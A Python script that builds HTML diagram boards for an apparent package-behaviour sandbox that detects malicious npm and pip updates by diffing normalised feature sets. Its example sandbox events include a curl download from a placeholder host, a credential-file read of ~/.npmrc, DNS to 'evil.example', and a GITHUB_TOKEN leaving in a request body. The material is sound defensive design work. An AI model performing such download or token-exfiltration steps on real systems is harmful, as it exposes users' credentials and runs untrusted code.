import os, json
ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

src = open(ROOT + '/design/generators/gen.py').read()
marker = '# =====================================================================\n# Board 1'
exec(src.split(marker)[0])


def raw(self, x, y, w, h, text, kind='neutral', size=13, weight=400, align='left', color=INK):
    bg, bd = KINDS[kind]
    self.cards.append(
        f'<div style="position: absolute; left: {x}px; top: {y}px; width: {w}px; height: {h}px; box-sizing: border-box; padding: 10px 14px; display: flex; align-items: center; justify-content: {"flex-start" if align=="left" else "center"}; text-align: {align}; background: {bg}; border: 1.5px solid {bd}; border-radius: 10px; color: {color}; line-height: 1.35">'
        f'<span style="font-family: {MONO}; font-size: {size}px; font-weight: {weight}">{text}</span></div>')


Board.raw = raw

# =====================================================================
# Board 6: raw events -> features
# =====================================================================
b = Board(1440, 948, 'From Raw Events to Features')
b.header('From raw events to features',
         'Noisy sandbox events go in. Short, stable strings come out. Every row applies one or two rules.',
         [('neutral', 'Raw event'), ('good', 'Feature in the profile'), ('obs', 'Normalization rule')])
b.band(64, 188, 1312, 484, label='WORKED EXAMPLES')
b.text(96, 232, 460, 'RAW EVENT FROM THE SANDBOX', size=12, weight=500, color=MUTED, mono=True)
b.text(804, 232, 480, 'FEATURE IN THE PROFILE', size=12, weight=500, color=MUTED, mono=True)
examples = [
    ('openat /home/sandbox/.npmrc', 'file.read:credential:~/.npmrc', 'template, categorize'),
    ('write /tmp/npm-38271-abc/node_modules/foo/x.js', 'file.write:package_own:&lt;PKG&gt;/x.js', 'template, collapse random'),
    ('execve /usr/bin/curl -s -o /tmp/tmp-8f3a1c http://x.example/p  (pid 4127)', 'exec:curl', 'keep binary, drop args and PID'),
    ('connect 10.0.0.2:443  (dns lookup: api.github.com)', 'net.connect:api.github.com:443', 'keep domain and port'),
]
for k, (rawtxt, feat, rule) in enumerate(examples):
    top = 256 + k * 104
    cy = top + 36
    b.raw(96, top, 460, 72, rawtxt, 'neutral', size=12.5)
    b.raw(804, top, 480, 72, feat, 'good', size=14, weight=500)
    b.arrow(556, cy, 804, cy, f'From the raw event to its feature, rule: {rule}', rule)
b.band(64, 704, 1312, 180, label='SIX NORMALIZATION RULES')
rules = [
    ('Template paths', 'A temp package folder becomes &lt;PKG&gt;, the home folder becomes ~'),
    ('Collapse random names', 'Hex strings, UUIDs and temp suffixes become &lt;RAND&gt;'),
    ('Categorize files', 'credential, ssh_key, browser_data, tmp, package_own and so on'),
    ('Presence, not counts', 'Read it at all, not how many times or when'),
    ('Sort and dedupe', 'Same behavior gives byte-identical JSON and the same hash'),
    ('Trim arguments', 'Keep the binary and argument shape. The raw line goes to evidence'),
]
for i, (t, s) in enumerate(rules):
    b.card(96 + i * 212, 756, 188, 96, t, s, 'obs')
b.save('Normalize.dc.html')

# =====================================================================
# Board 7: anatomy of a profile
# =====================================================================
b = Board(1440, 948, 'Anatomy of a Profile')
b.header('Anatomy of a profile',
         'One JSON document per package version. Five top-level parts, and every feature inside carries its own proof.',
         [('neutral', 'Facts about the run'), ('obs', 'Observed behavior'), ('bait', 'Honeytoken events'), ('good', 'How the diff uses it')])
b.card(560, 200, 320, 72, 'Behavior profile', 'One JSON document per package version', 'neutral', strong=True)
tops = 340
lefts = [64, 334, 604, 874, 1144]
cx = [l + 116 for l in lefts]
kids = [
    ('Metadata', 'Name, version, tarball hash, pinned dependency tree, sandbox and tool versions', 'neutral'),
    ('Static facts', 'Lifecycle scripts, wheel or sdist, native addons. Read without running anything', 'neutral'),
    ('Install phase', 'Everything observed during npm install or pip install', 'obs'),
    ('Import phase', 'Everything observed on require or import', 'obs'),
    ('Canary events', 'Which honeytoken was touched, how, and in which phase', 'bait'),
]
for l, (t, s, k) in zip(lefts, kids):
    b.card(l, tops, 232, 130, t, s, k)
# one to many connector
b._seg(720, 272, 720, 306, False)
b._seg(cx[0], 306, cx[-1], 306, False)
names = [k[0] for k in kids]
for c, n in zip(cx, names):
    b.arrow(c, 306, c, tops, f'From Behavior profile to {n}')
# phase families
b.band(604, 508, 696, 208, label='INSTALL AND IMPORT EACH HOLD THREE FAMILIES')
fam = [
    ('Processes', 'Binary names and the parent chain, never PIDs'),
    ('Files', 'A category plus a templated path, such as a credential file read'),
    ('Network', 'Domain and port. Under the sinkhole the domain is the real intent'),
]
for i, (t, s) in enumerate(fam):
    b.card(628 + i * 228, 564, 196, 120, t, s, 'obs')
b.arrow(720, 470, 720, 508, 'From Install phase to its three families')
b.arrow(990, 470, 990, 508, 'From Import phase to its three families')
# per-feature panel
b.band(64, 508, 508, 208, label='EVERY FEATURE ALSO CARRIES')
per = [
    ('id', 'The normalized string the diff compares'),
    ('origin', 'The package itself, or which dependency ran the code'),
    ('evidence', 'Pointer to the first raw event, for the score reasons'),
]
for i, (t, s) in enumerate(per):
    b.card(88 + i * 160, 564, 148, 120, t, s, 'neutral')
# bottom strip
b.raw(64, 764, 640, 120,
      'exec:node<br>file.read:credential:~/.npmrc<br>net.dns:evil.example', 'neutral', size=14, weight=500)
b.text(64, 740, 640, 'A FEATURE SET LOOKS LIKE THIS', size=12, weight=500, color=MUTED, mono=True)
b.card(736, 764, 640, 120, 'Why plain strings',
       'The diff becomes set subtraction: features in the new version minus features in the old one. It is deterministic and explainable.', 'good')
b.save('Anatomy.dc.html')

# =====================================================================
# Board 8: stable vs flaky, and the baseline
# =====================================================================
b = Board(1440, 1012, 'Stable Sets and Baselines')
b.header('Stable sets and baselines',
         'Two ways to stop false alarms: run each version several times, and compare against more than one old version.',
         [('neutral', 'One run or version'), ('good', 'Trusted'), ('bait', 'Ignored or low weight'), ('bad', 'False alarm'), ('obs', 'Candidate version')])
b.band(64, 188, 1312, 450, label='A · RUN EACH VERSION THREE TIMES')
runs = [
    ('Run 1', 'exec:node<br>exec:sh<br>file.write:tmp:&lt;RAND&gt;', 252),
    ('Run 2', 'exec:node<br>exec:sh', 380),
    ('Run 3', 'exec:node<br>exec:sh<br>net.dns:telemetry.example', 508),
]
for t, s, y in runs:
    b.card(96, y, 300, 100, t, s, 'neutral')
b._seg(396, 302, 460, 302, False)
b._seg(396, 558, 460, 558, False)
b._seg(460, 302, 460, 558, False)
b.arrow(396, 430, 520, 430, 'From the three runs to the merge step')
b.card(520, 390, 200, 80, 'Keep what every run shows', 'The intersection of the runs', 'neutral')
b._seg(720, 430, 760, 430, False)
b._seg(760, 350, 760, 510, False)
b.arrow(760, 350, 800, 350, 'From the merge step to the stable set')
b.arrow(760, 510, 800, 510, 'From the merge step to the flaky set')
b.card(800, 310, 300, 80, 'Stable set', 'In every run. This goes into the diff', 'good')
b.card(800, 470, 300, 80, 'Flaky set', 'In some runs only. Ignored or weighted low', 'bait')
b.text(1140, 300, 196, 'Retries, races and temp names change from run to run. Only behavior that repeats is trusted. The cost is three times the compute, which is cheap at this scale.', size=13, color=MUTED, lh=19)
b.band(64, 678, 1312, 270, label='B · CHOOSE THE BASELINE')
vers = [
    ('v1.8', 'Telemetry host: seen', 'neutral'),
    ('v1.9', 'Telemetry host: seen', 'neutral'),
    ('v2.0', 'Telemetry host: skipped this time', 'bait'),
    ('v2.1', 'Telemetry host: seen (candidate)', 'obs'),
]
for i, (t, s, k) in enumerate(vers):
    b.card(96 + i * 230, 768, 190, 96, t, s, k)
b._seg(976, 816, 1008, 816, False)
b._seg(1008, 766, 1008, 878, False)
b.arrow(1008, 766, 1040, 766, 'From v2.1 to the previous-version-only verdict')
b.arrow(1008, 878, 1040, 878, 'From v2.1 to the union-of-three verdict')
b.card(1040, 724, 300, 84, 'Previous version only', 'v2.1 looks like it added the host: false alarm', 'bad')
b.card(1040, 836, 300, 84, 'Union of the last three', 'v2.1 is not new: no alert', 'good')
b.save('Stability.dc.html')

# =====================================================================
# Board 9: what can be seen
# =====================================================================
b = Board(1440, 856, 'What the Sandbox Can See')
b.header('What the sandbox can and cannot see',
         'File reads are syscalls, so they show up. Environment variable reads are not, so you catch the token leaving instead.',
         [('bad', 'Untrusted package code'), ('iso', 'Isolation layer'), ('obs', 'Observer'), ('bait', 'Honeytoken alert')])
lanes = [(188, 'LANE 1 · TOKEN IN A FILE'), (400, 'LANE 2 · TOKEN IN AN ENVIRONMENT VARIABLE'), (612, 'LANE 3 · THE SAME TOKEN LEAVING THE SANDBOX')]
for y, lab in lanes:
    b.band(64, y, 1312, 180, label=lab)
xs = [96, 432, 768, 1104]
Wc, Hc = 216, 100
# lane 1
y = 244
b.card(xs[0], y, Wc, Hc, 'Package', 'Reads ~/.npmrc', 'bad')
b.card(xs[1], y, Wc, Hc, 'Sentry', 'Handles the open call, so it knows', 'iso')
b.card(xs[2], y, Wc, Hc, 'Trace event', 'file.read:credential:~/.npmrc', 'obs')
b.card(xs[3], y, Wc, Hc, 'Canary alert', 'A honeytoken file was read', 'bait')
for i, (l, a) in enumerate([('open file', 'Package to Sentry'), ('emits', 'Sentry to Trace event'), ('rule match', 'Trace event to Canary alert')]):
    b.arrow(xs[i] + Wc, y + 50, xs[i + 1], y + 50, f'From {a}, {l}', l)
# lane 2
y = 456
b.card(xs[0], y, Wc, Hc, 'Package', 'Reads process.env.GITHUB_TOKEN', 'bad')
b.card(xs[1], y, Wc, Hc, 'Sentry', 'The environment arrived at launch. No call to see.', 'iso')
b.card(xs[2], y, Wc, Hc, 'No event', 'Nothing is recorded for this read', 'bad')
b.arrow(xs[0] + Wc, y + 50, xs[1], y + 50, 'From Package to Sentry, a plain memory read', 'no syscall')
b.arrow(xs[1] + Wc, y + 50, xs[2], y + 50, 'From Sentry to No event, nothing to trace', 'nothing')
b.text(xs[3], y + 20, 216, 'Reading an env var is not a syscall, so the kernel never sees it.', size=13, color=MUTED, lh=19)
# lane 3
y = 668
b.card(xs[0], y, Wc, Hc, 'Package', 'Sends the token in a request', 'bad')
b.card(xs[1], y, Wc, Hc, 'Logging proxy', 'Records every request body', 'obs')
b.card(xs[2], y, Wc, Hc, 'Token value found', 'The fake value appears in the body', 'obs')
b.card(xs[3], y, Wc, Hc, 'Canary alert', 'The honeytoken leaked out', 'bait')
for i, (l, a) in enumerate([('sends request', 'Package to Logging proxy'), ('scans body', 'Logging proxy to Token value found'), ('match', 'Token value found to Canary alert')]):
    b.arrow(xs[i] + Wc, y + 50, xs[i + 1], y + 50, f'From {a}, {l}', l)
b.save('Visibility.dc.html')

# =====================================================================
# canvas.json: add the new boards to the existing index
# =====================================================================
cj = ROOT + '/design/generators/canvas-current.json'
canvas = json.load(open(cj))
new = {
    'Normalize.dc.html': {"x": 0, "y": 3856, "w": 1440, "h": 948, "title": "6 · Raw events to features"},
    'Anatomy.dc.html': {"x": 1520, "y": 3856, "w": 1440, "h": 948, "title": "7 · Anatomy of a profile"},
    'Stability.dc.html': {"x": 0, "y": 4924, "w": 1440, "h": 1012, "title": "8 · Stable sets and baselines"},
    'Visibility.dc.html': {"x": 1520, "y": 4924, "w": 1440, "h": 856, "title": "9 · What can be seen"},
}
for k, v in new.items():
    canvas['boards'][k] = v
    if k not in canvas['order']:
        canvas['order'].append(k)
canvas['notes']['t2'] = {"x": 0, "y": 3596, "text": "The behavior profile format", "kind": "title1", "maxW": 2960}
json.dump(canvas, open(os.path.join(OUT, 'canvas.json'), 'w'), indent=1)
print('ok2')
